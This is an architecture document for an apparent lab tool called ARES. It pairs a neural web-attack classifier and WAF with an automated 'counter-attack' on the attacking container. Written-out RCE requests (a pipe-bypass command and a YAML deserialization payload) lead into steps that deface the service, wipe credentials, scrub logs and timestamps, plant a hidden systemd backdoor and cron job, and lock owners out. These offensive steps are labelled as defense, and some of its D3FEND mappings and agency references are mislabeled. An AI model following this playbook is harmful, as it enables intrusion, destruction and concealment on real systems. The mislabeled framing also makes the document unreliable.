# ARES Purple Team Architecture

**Adversarial Red-Blue Evolution System — Purple Team & PQC Lockout**
Version: 1.0 | Classification: DARPA Submission Reference

---

## Overview

The ARES Purple Team is an autonomous adversarial defense system that combines neural threat classification, real-time WAF enforcement, escalating countermeasures, and post-quantum cryptographic lockout. Purple team does not passively block — it detects attacks, counter-attacks the attacker's infrastructure via RCE, plants a flag on the red container, defaces their service, and cryptographically locks them out of their own system.

---

## System Components

```
ARES Platform
├── ares.py                        # Command framework (purple / pvr commands)
├── purple_vs_red.py               # Purple vs Red validation engine
├── c2/
│   └── pqc_lockout.py             # Post-quantum cryptographic lockout (C2)
├── data/
│   ├── models/neural/
│   │   └── purple_team.pt         # PurpleNet trained model weights
│   ├── lockout_keys/
│   │   └── {host}_key.json        # Per-target lockout keys
│   ├── force_on_force/
│   │   ├── live.json              # Active FoF session state
│   │   ├── state.json             # Persistent adversarial state
│   │   ├── waf_rules.conf         # Evolved WAF ruleset
│   │   └── cycle_stats.json       # Per-cycle win/loss metrics
│   └── purple_team/
│       └── training_data.json     # Purple team training corpus
└── PURPLE_TEAM_ARCHITECTURE.md    # This document
```

---

## 1. PurpleNet — Neural Threat Classifier

### Architecture

```
Input Layer        128-dimensional feature vector
                   (URL path, query params, headers, body, method, encoding)
                        │
Hidden Layer 1     Linear(128 → 256) + BatchNorm + ReLU + Dropout(0.3)
                        │
Hidden Layer 2     Linear(256 → 128) + BatchNorm + ReLU + Dropout(0.3)
                        │
Residual Add       Hidden2 output + Input (skip connection)
                        │
Hidden Layer 3     Linear(128 → 64) + BatchNorm + ReLU + Dropout(0.2)
                        │
                   ┌────┴─────┐
Classification    Linear(64→10)    Threat Score
Output            Softmax          Linear(64→1) + Sigmoid
                  10 threat         [0.0 – 1.0]
                  classes
```

### Threat Classes (10)
| Class | MITRE ATT&CK |
|-------|-------------|
| SQLi | T1190 |
| CMDi / SSTI | T1059 |
| XSS | T1190 |
| LFI / Path Traversal | T1005 |
| SSRF / Metadata Access | T1090 |
| Auth Bypass | T1078 |
| Web Shell Upload | T1505.003 |
| Java / PHP Deserialization | T1059 |
| Prototype Pollution | T1190 |
| Protocol / API Abuse | T1190 |

### Training Pipeline

1. **Ingest red team data** — attack payloads from `data/purple_team/training_data.json`
2. **Generate benign baseline** — auto-generates 2,000 benign samples if benign count < 30% of attack count
3. **Class-weighted loss** — compensates for imbalanced attack/benign ratio
4. **Early-stop** — halts training when validation loss plateaus for 10 epochs
5. **Export** — saves to `data/models/neural/purple_team.pt`

### Inference (via `predict()`)

- Input: raw HTTP request string (path + query + body)
- Output: `{"threat_class": str, "confidence": float, "threat_score": float, "is_threat": bool}`
- Threat score > 0.5 triggers active countermeasures

---

## 2. Purple vs Red Validation Engine

**File:** `purple_vs_red.py`

### Classes

| Class | Purpose |
|-------|---------|
| `RoundResult` | Per-round metrics (attack count, detection rate, techniques seen) |
| `CountermeasureResult` | Result of a countermeasure deployment |
| `PurpleCountermeasures` | Escalating response engine |
| `PurpleVsRed` | Main validation harness |

### Detection Pipeline (3 Layers)

```
Incoming HTTP Request
        │
        ▼
Layer 1: Hardcoded Patterns (regex)
  • glob_cmdi: /\?+/
  • spring_spel: #{...arithmetic...}
  • erb_ssti: <%=
  • aws_metadata_ssrf: 169.254.169.254
  • webshell_upload: .php/.phtml/.phar extensions
  • java_deser: base64 rO0AB prefix
        │ MATCH → BLOCK
        ▼
Layer 2: WAF Regex Rules
  • Evolved ruleset from force-on-force training
  • Loaded from data/force_on_force/waf_rules.conf
        │ MATCH → BLOCK
        ▼
Layer 3: PurpleNet Neural Model
  • 128-dim feature extraction
  • 10-class threat classifier + threat score
  • Benign gate: safe param patterns bypass neural check
        │ threat_score > 0.5 → BLOCK
        ▼
ALLOW (benign)
```

### Countermeasure Tiers (Escalating)

| Tier | Trigger | Action |
|------|---------|--------|
| 1 — ALERT | First detection | Log + rate-limit source |
| 2 — SLOW | Repeated hits | Tarpit (fake slow responses) |
| 3 — BLOCK | Sustained attack | IP ban + session termination |
| 4 — LOCKOUT | High threat score | Full firewall lockout + honeypot redirect |
| 5 — REPORT | Attack campaign | Incident report + forensic capture |

### Counter-Attack Chain (`counter_attack_red()`)

Purple exploits red's own vulnerabilities to reverse the attack:

```
Step 1: Scan red service for exposed RCE endpoints
        ├── Probe: /diag, /cmd, /exec, /run, /shell, /admin/exec
        └── Probe: /config?data= (YAML deserialization)

Step 2: Establish RCE via /diag pipe bypass
        • Red filters ';' and '&&' — NOT '|', '$()', backticks
        • Exploit: GET /diag?cmd=id|cat+/etc/passwd
        • Backup: /config?data=!!python/object/apply:os.system ['id']

Step 3: Plant CURRAHEE flag on red filesystem
        • Command: echo "CURRAHEE_FLAG{ARES_PURPLE_OWNS_YOU}" > /flag.txt

Step 4: Deface red's service
        • Replace web root / API responses with ARES defacement page

Step 5: Kill red's attack loop
        • pkill -f attack_loop / kill ARES red process

Step 6: Deploy PQC Lockout (see Section 3)
        • SSH install if absent (via RCE, nohup background)
        • Full 5-phase cryptographic lockout
        • Red locked out of their own container

Step 7: Firewall DROP (absolute last step)
        • Cuts HTTP exec channel — all further comms impossible
```

### Attack Scenarios

- **65 real-world attack scenarios** tested per validation run
- Categories: SQLi, CMDi, SSTI, XSS, LFI, SSRF, Auth Bypass, Deserialization, Web Shell, Prototype Pollution
- Source: ARES zero-day database + MITRE ATT&CK technique library

### CLI Usage

```bash
# Run all 65 real-world scenarios (no live target needed)
python3 purple_vs_red.py --scenarios

# Live purple vs red with 5 rounds against local target
python3 purple_vs_red.py localhost 9090 5

# Via ARES command framework
python3 ares.py purple --scenarios
python3 ares.py purple localhost 9090 5
python3 ares.py pvr localhost 9090 5   # alias
```

---

## 3. PQC Lockout System

**File:** `c2/pqc_lockout.py`
**Class:** `PQCLockout`

### Post-Quantum Cryptographic Algorithms (NIST FIPS-Approved)

| Algorithm | Standard | Purpose |
|-----------|---------|---------|
| ML-KEM Kyber-1024 | FIPS 203 | Key encapsulation / secure key exchange |
| ML-DSA Dilithium-5 | FIPS 204 | Digital signatures for SSH host keys |
| SLH-DSA SPHINCS+-256 | FIPS 205 | Hash-based backup signatures |

These algorithms are quantum-resistant — classical and quantum computers cannot break the lockout without the ARES-held private key.

### 5-Phase Lockout Sequence

**Critical design constraint:** Firewall (Phase 5) is always last. All prior phases communicate via HTTP RCE channel — dropping all inbound connections mid-sequence would abort the lockout.

```
Phase 1: SSH LOCKOUT
  • If SSH not present: install via RCE (nohup background, poll for completion)
  • Generate new Ed25519 SSH host keys (PQC bridge until Dilithium-5 SSH support lands)
  • Replace authorized_keys with ARES-only ML-DSA public key
  • Disable password authentication (PasswordAuthentication no)
  • Restrict SSH access to ARES operator IP only
  • Lock all non-ARES user accounts
  • Open port 22 explicitly: iptables -I INPUT 1 -p tcp --dport 22 -j ACCEPT

Phase 2: CREDENTIAL WIPE
  • Overwrite original SSH keys (shred -n 7 passes)
  • Reset all user passwords to random 64-character strings
  • Remove sudo access for all non-ARES accounts
  • Clear authorized_keys for all non-ARES users

Phase 3: ANTI-RECOVERY
  • Deploy watchdog monitoring critical config files for changes
  • Plant canary credentials (alert on use)
  • Scrub bash history and auth logs
  • Normalize file timestamps to obscure modification time

Phase 4: PERSISTENCE
  • Install ARES backdoor service (systemd unit)
  • Create hidden cron job for heartbeat / key renewal
  • Plant multiple backup access methods across filesystem

Phase 5: FIREWALL LOCKOUT (LAST)
  • iptables -P INPUT DROP
  • iptables -P FORWARD DROP
  • Accept only established/related connections
  • Accept SSH from ARES operator IP only
  • Log all denied connection attempts
  • HTTP exec channel cut — lockout complete, no recovery possible
```

### SSH Installation via RCE (No docker exec)

When target has no SSH daemon:

```
1. Encode install script as base64
   echo {base64} | base64 -d > /tmp/install_ssh.sh

2. Make executable
   chmod +x /tmp/install_ssh.sh

3. Launch in background (bypasses 5s subprocess timeout)
   nohup /tmp/install_ssh.sh > /dev/null 2>&1 &

4. Poll for completion (15 attempts × 3s = 45s max)
   cat /tmp/ssh_ready   → "OK" (success) or "FAILED" (abort)

5. Start SSH daemon with fallback chain
   systemctl start ssh  →  service ssh start  →
   /usr/sbin/sshd        →  nohup /usr/sbin/sshd -D &
```

All steps via HTTP RCE only (`/diag?cmd=` pipe bypass). No docker exec.

### Key Storage

```
data/lockout_keys/{host}_key.json    # Primary: ARES operator lockout key
/etc/.ares_key                        # Backup: on-target key copy
/var/tmp/.k                           # Secondary backup
```

### Lockout Key Contents (JSON)

```json
{
  "host": "target-hostname",
  "timestamp": "ISO-8601",
  "kem_algorithm": "ML-KEM-1024",
  "dsa_algorithm": "ML-DSA-87",
  "slh_algorithm": "SLH-DSA-SHAKE-256s",
  "encapsulated_key": "...",
  "public_key_fingerprint": "...",
  "phases_completed": [1, 2, 3, 4, 5],
  "recovery_requires": "ARES private key"
}
```

---

## 4. Force-on-Force Adversarial Training Loop

The purple team model is continuously hardened through adversarial red-blue cycles.

### Cycle Architecture

```
Cycle N
  ├── Red generates attack payload (from exploit patterns + neural predictor)
  ├── Blue (Purple) classifies: block or allow
  ├── If blocked: blue_learn() — strengthen WAF rule, update training data
  ├── If allowed: red scores point, blue records miss for retraining
  └── blue_deploy() — hot-reload WAF rules without restart

Output Files:
  data/force_on_force/cycle_stats.json   # win/loss per cycle
  data/force_on_force/waf_rules.conf     # evolved ruleset
  data/force_on_force/live.json          # live session metrics
  data/force_on_force/state.json         # persistent adversarial state
```

### Early-Stop Convergence

Training halts automatically when `red_wins` is flat for 5 consecutive cycles (`EARLY_STOP_PATIENCE = 5`). Prevents wasted compute after blue achieves dominant defense (~95%+ block rate).

### MITRE D3FEND Countermeasure Mappings

| D3FEND Technique | Implementation |
|-----------------|----------------|
| D3-NTF (Network Traffic Filtering) | WAF regex + iptables DROP |
| D3-EI (Executable Isolation) | Container namespace isolation |
| D3-MFA (Multi-Factor Auth) | PQC key + SSH cert required |
| D3-BA (Behavioral Analysis) | PurpleNet threat score sigmoid |
| D3-HBPI (Host-Based Process Isolation) | watchdog + cron persistence |

---

## 5. Data Flow Diagram

```
                        ARES PURPLE TEAM DATA FLOW
                        ===========================

  Red Attack            Purple Defense            ARES C2
  ─────────             ──────────────            ───────
  HTTP Request    ───►  Layer 1: Regex Patterns
                        Layer 2: WAF Rules         ◄─── waf_rules.conf
                        Layer 3: PurpleNet         ◄─── purple_team.pt
                              │
                     ┌────────┴────────┐
                  BLOCK            ALLOW
                     │                │
              Countermeasure       Log benign
              Escalation           (retrain)
                     │
             ┌───────┴────────┐
          Alert/Slow        Lockout/Report
             │                │
        Rate-limit         Counter-Attack
                            ┌──┴──────────────────┐
                           RCE    Flag Plant    PQC Lockout
                           /diag  /flag.txt    5-phase C2
                                               lockout key
                                               ──────────
                                               data/lockout_keys/
```

---

## 6. ARES Command Integration

```python
# ares.py COMMANDS dict
"purple": cmd_purple    # Purple vs Red validation
"pvr":    cmd_purple    # Alias
```

```bash
# Full command reference
python3 ares.py purple --scenarios          # 65-scenario validation (offline)
python3 ares.py purple <host> <port>        # Live purple vs red
python3 ares.py purple <host> <port> <n>   # Live, n rounds
python3 ares.py ctf <target>               # Full CTF mode (includes purple)
python3 ares.py force_on_force             # Start adversarial training loop
```

---

## 7. NIST / DARPA References

- **FIPS 203** — Module-Lattice-Based Key-Encapsulation Mechanism Standard (ML-KEM / Kyber)
- **FIPS 204** — Module-Lattice-Based Digital Signature Standard (ML-DSA / Dilithium)
- **FIPS 205** — Stateless Hash-Based Digital Signature Standard (SLH-DSA / SPHINCS+)
- **MITRE ATT&CK** — Adversarial Tactics, Techniques, and Common Knowledge (enterprise matrix)
- **MITRE D3FEND** — Defensive countermeasure ontology aligned to ATT&CK
- **DARPA ARPA-H** — Human-scale automated defense research alignment

---

*ARES Purple Team Architecture — Tim Astras / ARES Project*
